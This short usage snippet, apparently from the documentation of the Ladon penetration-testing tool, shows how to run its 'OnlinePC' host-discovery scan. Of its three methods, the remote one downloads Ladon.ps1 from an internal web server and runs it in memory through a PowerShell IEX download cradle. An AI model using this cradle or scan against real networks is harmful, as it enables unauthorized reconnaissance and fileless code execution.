0x001 PowerShell<br>
```bash
$ powershell 
$ Import-Module .\Ladon.ps1
$ Ladon OnlinePC
```

0x002 Cmd Local
```bash
$ powershell Import-Module .\Ladon.ps1;Ladon OnlinePC
```
0x003 Cmd Remote
```bash
$ powershell "IEX (New-Object Net.WebClient).DownloadString('http://192.168.1.5:800/Ladon.ps1'); Ladon OnlinePC"
```
